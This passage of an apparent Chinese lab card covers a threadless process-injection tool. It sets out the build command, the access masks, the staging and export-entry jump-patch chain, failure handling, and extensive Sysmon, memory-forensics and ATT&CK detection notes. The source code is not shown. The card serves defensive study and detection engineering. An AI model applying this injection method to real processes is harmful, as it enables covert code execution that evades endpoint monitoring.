检测/噪声：Sysmon 10 `ProcessAccess`（`GrantedAccess=0x1438`，无 `0x2`）与 7 `ImageLoaded`（自建测试 DLL，磁盘哈希不变）；不产生 Sysmon 8 `CreateRemoteThread`；目标模块 `.text` 页 `PAGE_EXECUTE_READWRITE` 短暂切换与导出入口 14 字节 `FF 25` 补丁、私有可执行暂存页构成内存侧特征，详见「对应检测观测」。
构建：`cl /nologo /EHsc /std:c++17 /utf-8 /W3 /O2 ThreadlessInject.cpp kernel32.lib`（MSVC 19.3x，VS 2022 17.x x64 开发者命令提示符；Windows SDK 10.0.22621；输出 `ThreadlessInject.exe`，编译产物不提交；仅静态撰写与核对，本次未执行编译或运行）。

## 预期行为与失败分支

正常链路：合并 `<TARGET_PID>`、`<SHELLCODE_FILE>`、`<LOG_LEVEL>`、`<CONFIG_FILE>` 并校验（`config.loaded`）→ 读自备测试桩（`payload.loaded`）→ 用 `PROCESS_QUERY_LIMITED_INFORMATION` 取目标镜像名并 `IsWow64Process2` 确认 AMD64，排除系统关键进程（`target.check`）→ 以 `0x1438` 打开目标 → Toolhelp32 枚举 `--lab-dir` 下的自建测试 DLL（`module.found`）→ 读远程 PE 导出表定位 `--export` 入口并核对磁盘 14 字节前导（`export.resolve`）→ `VirtualAllocEx(PAGE_READWRITE)` + `WriteProcessMemory` 写标记、前导桩与测试桩，`VirtualProtectEx(PAGE_EXECUTE_READ)`（`staging.ok`）→ 记录原 14 字节与原保护，`VirtualProtectEx(.text, PAGE_EXECUTE_READWRITE)` → 写 14 字节 `FF 25 00 00 00 00 <8字节地址>` → `FlushInstructionCache` → 恢复原保护（`patch.ok`）→ 轮询标记等待目标自然调用（`trigger.hit`）→ 静置后恢复原 14 字节与原保护（`restore.ok`）→ 默认保留暂存区或按 `--free-alloc` 释放（`alloc.kept`/`alloc.freed`）。

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| 权限不足（`OpenProcess` 返回 `ERROR_ACCESS_DENIED`，含 PPL/受保护进程；文件读取被拒） | 记 `target.check`/`payload.load`，未改动目标，关闭句柄退出 | 4 | `E_PERM` |
| 未知参数、缺值、越界、`--pid 0/4/当前 PID`、缺 `--lab-ack`、目标为系统关键进程、模块/导出名非法、路径超 260 字符、显式 `--config` 不存在 | 校验阶段拒绝，不打开进程 | 1 | `E_ARG`（`fatal`）；文件不存在为 `E_NOT_FOUND` |
| `CSKF_TARGET_PID=abc`、JSON `target_pid` 为字符串或小数、`CSKF_LOG_LEVEL` 非法 | 按 D02 数值/类型校验失败 | 3 | `E_VERIFY` |
| JSON 空文件、超 1 MiB、BOM、非 UTF-8、语法错误、重复键、顶层非对象、多余尾内容 | 配置层拒绝 | 3 | `E_JSON` |
| 测试桩为空或超 16 MiB / 读取 I/O 错误 | `payload.load` 拒绝 | 2/3 | `E_VERIFY`/`E_INTERNAL` |
| 目标为 WOW64、模块不在 `--lab-dir` 下、导出不存在或为转发导出、导出不在 `.text` 可用范围或剩余不足 14 字节、远程入口 14 字节与磁盘不符或已有跳转、`.text` 原保护不可执行 | `arch.fail`/`module.found`/`export.resolve`/`export.verify`/`protect.fail` 拒绝，未写补丁 | 3 | `E_VERIFY` |
| `VirtualAllocEx`/`VirtualProtectEx`/`WriteProcessMemory`/`ReadProcessMemory` 非权限错误、目标在等待期退出、恢复原字节失败、意外异常 | 守卫尽力恢复原字节与保护；目标已退出则不恢复、不释放 | 2 | `E_INTERNAL` |
| `--wait-ms` 内未观测到自然调用（目标函数未被稳定调用或周期大于等待窗口） | 恢复原 14 字节与原保护、释放暂存区后退出 | 2 | `E_TIMEOUT`（`restore.ok`） |
| `FlushInstructionCache` 失败 | 仅记 `flush.warn` 并继续；CPU 可能执行旧缓存指令，需靶场复核 | 不改变主流程 | `WARN` |
| 触发后静置期内目标崩溃（非法测试桩或 CFG/CET/ACG/HVCI 拦截） | 若恢复读写入口成功则记 `restore.ok` 退出 0，否则记 `restore.fail` 退出 2 | 0/2 | `E_OK`/`E_INTERNAL` |
| `--selftest` | 只做配置合并与测试桩读取校验；不打开进程、不分配或改写内存 | 0/2/3 | `selftest.ok`/`E_VERIFY` |
| 日志级别过滤 | 低于 `<LOG_LEVEL>` 的日志不输出；`--log-level ERROR` 时成功流程 `stderr` 无输出但退出码仍为 0 | — | — |

## 对应检测观测

以下观测点按 Microsoft 官方文档与库内检测资料整理；本卡只做静态撰写与核对，未在真实 Sysmon、EDR 或隔离靶场采集事件，字段命中条件与阈值需在隔离靶场按 D15/D16 核对后回填。库内衔接文档：[进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md)、[内存取证与痕迹：检测映射](../../../内存与执行环境/内存取证与痕迹/检测映射.md)、[Windows 审计与 Sysmon：检测映射](../../../检测工程与证据/Windows审计与Sysmon/检测映射.md)、[Sysmon 日志采集 README](../../../Sysmon日志采集/README.md)、[T1055 进程注入子技术对照与关键命令注释](../../../内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)、[Sigma 规则 README](../../../Sigma规则/README.md)。

- **Sysmon 事件 ID 10（ProcessAccess）**：`Microsoft-Windows-Sysmon/Operational` 中记录 `SourceImage`、`TargetImage`、`GrantedAccess`、`CallTrace`。本卡主句柄掩码 `0x1438` = `PROCESS_QUERY_INFORMATION`(0x400) | `PROCESS_QUERY_LIMITED_INFORMATION`(0x1000) | `PROCESS_VM_READ`(0x10) | `PROCESS_VM_WRITE`(0x20) | `PROCESS_VM_OPERATION`(0x8)，与 `CreateRemoteThread` 类注入的 `0x143A` 相比**没有 `PROCESS_CREATE_THREAD`(0x2)**；前置架构探测还产生一次 `GrantedAccess=0x1000` 的访问记录（部分 Sysmon 配置会过滤该只读掩码）。「对非系统自有进程申请 VM_READ+VM_WRITE+VM_OPERATION 且不申请 CREATE_THREAD」是本链在事件 10 上的可判读组合；库内 `模块化Sysmon检测配置-olafhartong/原文/` 的 `10_process_access/` 可用于核对字段名（规则命中结果写卡时回填）。
- **Sysmon 事件 ID 8（CreateRemoteThread）的阴性特征**：本链不调用 `CreateRemoteThread`/`NtCreateThreadEx`，正常情况下不产生事件 8，也不产生 Early Bird/APC 对应线程创建记录。事件 8 缺失不能单独判定无注入，须与事件 10 的高权限内存访问、模块代码页差异联合判读；若靶场自建进程本身周期性创建线程，应通过 `SourceImage`/`TargetImage` 与 `CallTrace` 排除背景噪声。
- **Sysmon 事件 ID 7（ImageLoad）**：目标加载自建测试 DLL 时记录 `Image`、`ImageLoaded`、`Hashes`、`Signed`、`SignatureStatus`、`ProcessGuid`/`ProcessId`（默认禁用、数据量大、签名异步生成；完整字段用 `sysmon64 -s` 核对）。本卡不改写磁盘 DLL，事件 7 的 `Hashes` 仍是原 DLL 哈希，Authenticode 签名仍显示有效；因此事件 7 只能确认自建模块被加载，不能证明代码页是否被改写。
- **模块代码页与磁盘文件哈希差异（核心观测）**：对 `--lab-dir` 内自建测试 DLL 的 `DllBase + .text VirtualAddress` 起读取 `.text` 字节算 SHA-256，与磁盘 `PointerToRawData` 起同长度字节比对；本卡在补丁窗口内产生两处差异：导出入口前 14 字节变为 `FF 25 00 00 00 00 <8字节地址>`，以及 `VirtualAllocEx` 产生的 `MEM_PRIVATE` 可执行暂存页含 `F3 0F 1E FA` + `push rax; mov rax, imm64; mov dword ptr [rax],1; pop rax` 前导与测试桩字节。在线可用 `VirtualQueryEx` 观察 `.text` 页 `Type == MEM_IMAGE`、`Protect` 在 `PAGE_EXECUTE_READ`(0x20) → `PAGE_EXECUTE_READWRITE`(0x40) → `0x20` 之间的短暂切换，并用 `ReadProcessMemory` 取页内容；离线可用 Volatility 的 `ldrmodules`/`vadinfo`/`malfind` 与磁盘映像逐页比对，方向见库内[内存取证与痕迹：检测映射](../../../内存与执行环境/内存取证与痕迹/检测映射.md)。由于程序在触发后恢复原 14 字节，窗口过后入口哈希会回到磁盘值，采集时机与频率直接决定命中率；暂存页默认保留至测试进程退出，是事后内存取证的稳定线索。
- **导出函数完整性校验与内存扫描**：对已加载模块导出表逐项取 `AddressOfFunctions[ordinal]` 指向的前 14 字节，与磁盘同名 DLL 对应 `PointerToRawData + (RVA - VirtualAddress)` 处字节比对，命中 `FF 25 00 00 00 00` 且跳转目标落在 `MEM_PRIVATE` 可执行 VAD 时判为可疑；该规则也可扫描其它 inline hook 形态，需以签名模块与合法热补丁白名单控制误报（写卡时回填具体规则 ID 与误报条件）。
- **ETW-TI 与进程命令行**：`Microsoft-Windows-Threat-Intelligence` 可观察 `NtAllocateVirtualMemory`、`NtWriteVirtualMemory`、`NtProtectVirtualMemory`、`NtFlushInstructionCache`、`NtQuerySystemInformation`（Toolhelp32 底层调用）与 `NtQueryInformationProcess` 相关调用；该提供程序受保护，普通 ETW 会话默认收不到，不能当作默认可见。Sysmon 事件 1 / Windows 安全日志 4688 的 `CommandLine` 含 `--pid`、`--shellcode`、`--lab-ack` 等参数；本程序不联网、不写注册表、不创建服务或计划任务。
- **Sysmon 事件 ID 25（ProcessTampering）与缓解面**：事件 25 主要覆盖进程映像替换/进程镂空，对已加载 DLL 导出入口 14 字节改写不保证命中；CFG 位图、CET IBT/Shadow Stack、ACG（`ProcessDynamicCodePolicy`）、HVCI/VBS 内存完整性属阻断或触发异常的缓解面，具体规则命中与误报条件需在靶场回填。
- **ATT&CK 回填**：`T1055`（Process Injection，基类）适用；`T1055.001`（DLL Injection）不适用（目标 DLL 已由自建进程自行加载，本卡不调用 `LoadLibrary`），`T1055.003`（Thread Execution Hijacking）不适用（未挂起线程、未改线程上下文），`T1620`（Reflective Code Loading）不适用（载荷由 `VirtualAllocEx`+`WriteProcessMemory` 写入而非反射映射 PE）。「无远程线程、改写已加载模块导出入口等待自然调用」在已对照的[子技术对照](../../../内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)中无独立子技术条目，按 `T1055` 基类记录并注明链路；对应 Sigma 规则 ID 与精确子技术归属**写卡时回填**。

## 清理与回滚

- 正常路径与超时未触发路径：`PatchGuard` 恢复导出入口原 14 字节与原 `.text` 保护并 `FlushInstructionCache`，`VirtualFreeEx` 释放暂存区，关闭目标进程句柄；核对导出入口字节与磁盘自建 DLL 一致。
- 触发后路径：入口已恢复，远程暂存区默认保留以避免释放仍在途调用可能引用的页；自建测试进程退出后地址空间由系统回收。显式 `--free-alloc` 在 `--settle-ms` 静置后调用 `VirtualFreeEx`，若失败记 `alloc.freed` WARN 且不重试强杀进程。
- 等待期目标已退出或恢复入口失败：不恢复、不释放、不调用远程线程执行 `VirtualFreeEx`；直接结束自建 `<TARGET_PID>` 测试进程或恢复隔离虚拟机快照，不按进程名批量结束系统进程。
- 删除测试产物：删除自备测试桩 `stub.bin`、靶场自建测试 DLL 与 EXE、编译产生的 `ThreadlessInject.exe`/`.obj`、临时 `cskf.json` 与重定向的日志副本；确认仓库中只保留本卡 Markdown，没有二进制、日志与临时脚本。
- 清理环境变量与配置：`CSKF_TARGET_PID`、`CSKF_SHELLCODE_FILE`、`CSKF_LOG_LEVEL`、`CSKF_CONFIG` 只在测试 shell 中临时设置，用 `Remove-Item Env:CSKF_*`（PowerShell）或 `unset CSKF_TARGET_PID CSKF_SHELLCODE_FILE CSKF_LOG_LEVEL CSKF_CONFIG`（Bash）清除，并在新开 shell 中核对不存在。
- 复验：若为采集事件临时调整 Sysmon 配置或开启 WER LocalDumps，用备份配置重新加载（`sysmon -c` 加备份配置文件路径）或恢复虚拟机快照；核对测试进程已退出、`--lab-dir` 无残留自建二进制、环境变量为空、Sysmon 配置与测试前一致，并比对模块 `.text` 与导出入口哈希已回到磁盘自建 DLL 的值。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)：代码卡卡头、代码单元、收尾四节与写入边界。
- [写作规范](../../../../../项目文档/写作规范.md)：写法与详尽注释要求。
- [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：占位符表、四层注入、JSON Lines 日志字段、退出码 0–4 与错误短码、依赖基线。
- [RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)：R-C2X-26 清单行、使用说明与完成标准。
- [免杀与终端规避代码卡 README](../README.md)：`注入/` 子目录用途与 R-C2X-26 行（本次交付按限制只写卡文件，未改 README 与交接表）。
- [免杀与终端规避 README](../../README.md)、[检测响应 README](../../../README.md)：主题目录与相邻入口。
- [进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md)、[内存取证与痕迹：检测映射](../../../内存与执行环境/内存取证与痕迹/检测映射.md)、[Windows 审计与 Sysmon：检测映射](../../../检测工程与证据/Windows审计与Sysmon/检测映射.md)：观测点、Sysmon 事件、ETW-TI 覆盖边界与离线内存证据等级。
- [Sysmon 日志采集 README](../../../Sysmon日志采集/README.md)：Sysmon 字段、配置与采集说明；其中 `模块化Sysmon检测配置-olafhartong/原文/` 的 `8_create_remote_thread/`、`10_process_access/` 用于核对字段名。
- [T1055 进程注入子技术对照与关键命令注释](../../../内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)、[Sigma 规则 README](../../../Sigma规则/README.md)：ATT&CK 子技术对照与规则方向。
- [ModuleStomping](ModuleStomping.md)、[CreateRemoteThread 写 Shellcode](CreateRemoteThread写Shellcode.md)：同目录代码卡结构、导出解析、退出码与日志写法参照。

### 官方文档与标准（取得日期 2026-12-22）

| 来源 | URL | 版本 | 核对内容 |
| --- | --- | --- | --- |
| Microsoft Learn：OpenProcess / Process Security and Access Rights | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-openprocess> ；<https://learn.microsoft.com/en-us/windows/win32/procthread/process-security-and-access-rights> | Windows SDK 10.0.22621 对应文档 | 访问权限位含义；PID 0 返回 `ERROR_INVALID_PARAMETER`；System/CSRSS 与受保护进程返回 `ERROR_ACCESS_DENIED` |
| Microsoft Learn：VirtualAllocEx / VirtualProtect / VirtualProtectEx | <https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualallocex> ；<https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualprotect> ；<https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualprotectex> | 同上 | 远程内存分配与页保护修改；`lpflOldProtect` 返回第一页旧保护且不能为 `NULL`；`PAGE_READWRITE`(0x04)、`PAGE_EXECUTE_READ`(0x20)、`PAGE_EXECUTE_READWRITE`(0x40) |
| Microsoft Learn：WriteProcessMemory / ReadProcessMemory | <https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-writeprocessmemory> ；<https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-readprocessmemory> | 同上 | 跨进程读写所需权限与字节数输出；须核对实际传输字节数 |
| Microsoft Learn：FlushInstructionCache | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-flushinstructioncache> | 同上 | 内存中修改代码后调用，否则 CPU 可能执行旧缓存指令；`hProcess` 需 `PROCESS_VM_OPERATION`；失败返回 0 |
| Microsoft Learn：CreateToolhelp32Snapshot / Module32FirstW / Module32NextW | <https://learn.microsoft.com/en-us/windows/win32/api/tlhelp32/nf-tlhelp32-createtoolhelp32snapshot> ；<https://learn.microsoft.com/en-us/windows/win32/api/tlhelp32/nf-tlhelp32-module32firstw> | 同上 | `TH32CS_SNAPMODULE` 枚举模块，`MODULEENTRY32W.szExePath` 与 `modBaseAddr` 含义 |
| Microsoft Learn：QueryFullProcessImageNameW / IsWow64Process2 | <https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-queryfullprocessimagenamew> ；<https://learn.microsoft.com/en-us/windows/win32/api/wow64apiset/nf-wow64apiset-iswow64process2> | 同上 | 取目标镜像路径与 `pProcessMachine`/`pNativeMachine`；非 WOW64 时 `pProcessMachine` 为 `IMAGE_FILE_MACHINE_UNKNOWN`；最低客户端 Windows 10 1709 |
| Microsoft Learn：PE Format / PE Header / Section Table / Export Table | <https://learn.microsoft.com/en-us/windows/win32/debug/pe-format> | 同上 | `IMAGE_DOS_HEADER.e_lfanew`、`IMAGE_NT_HEADERS64`、`IMAGE_EXPORT_DIRECTORY`、`IMAGE_SECTION_HEADER` 与转发导出语义 |
| Microsoft Learn：SetProcessMitigationPolicy / Control Flow Guard / CET | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-setprocessmitigationpolicy> ；<https://learn.microsoft.com/en-us/windows/win32/security/control-flow-guard> ；<https://learn.microsoft.com/en-us/windows/win32/secauthz/cet-overview> | 同上 | ACG 禁止修改现有可执行代码；CFG 位图校验间接调用目标；CET IBT 要求间接分支落点 `ENDBR64`、Shadow Stack 校验返回地址 |
| Microsoft Learn：Sysmon 事件 / Sysmon 下载页 | <https://learn.microsoft.com/en-us/windows/security/operating-system-security/sysmon/sysmon-events> ；<https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon> | Sysmon 官方发行版 | 事件 1/7/8/10/25 覆盖范围与字段提示；事件 7 默认禁用、签名异步生成；完整字段用 `sysmon64 -s` 核对 |
| MITRE ATT&CK：T1055 | <https://attack.mitre.org/techniques/T1055/> | 官方在线版本 | Process Injection 基类定义；子技术适用性见「对应检测观测」 |
| 项目补写（本文与所附源码） | 本卡，R-C2X-26；版本：文档核对稿 | 2026-12-22 | 原创 C++17 单文件实现、14 字节绝对跳转与标记前导设计、配置与日志适配、导出完整性核对；许可：MIT（项目补写）；取得日期：2026-12-22 |

未在官方文档中取得稳定结论的事项：Sysmon 7/8/10/25 与本链精确命中率及误报率、`VirtualProtectEx` 在启用 ACG/CFG/CET/HVCI 目标上的具体返回码与异常形态、CET IBT 对 `FF 25` 间接跳转的实际启用条件、导出入口 14 字节补丁对真实带热补丁/ETW 钩子模块的兼容性、以及库内 Sigma 规则 ID 与独立 ATT&CK 子技术归属，均**写卡时回填**。

### 许可

本文与所附源码为项目原创内容，采用 MIT 许可（项目补写）。文中引用的 Microsoft 产品名称、事件编号、API 名称、PE/Win32 结构字段、x64 指令编码、URL 与 MITRE ATT&CK 编号归各自发布方所有，仅作出处标注与事实核对；第三方文档的完整内容与使用条款以对应 URL 为准。文中不包含真实 C2 地址、令牌、凭据、主机名、用户名与真实恶意 shellcode，示例桩仅为无害返回指令。

取得日期：2026-12-22。
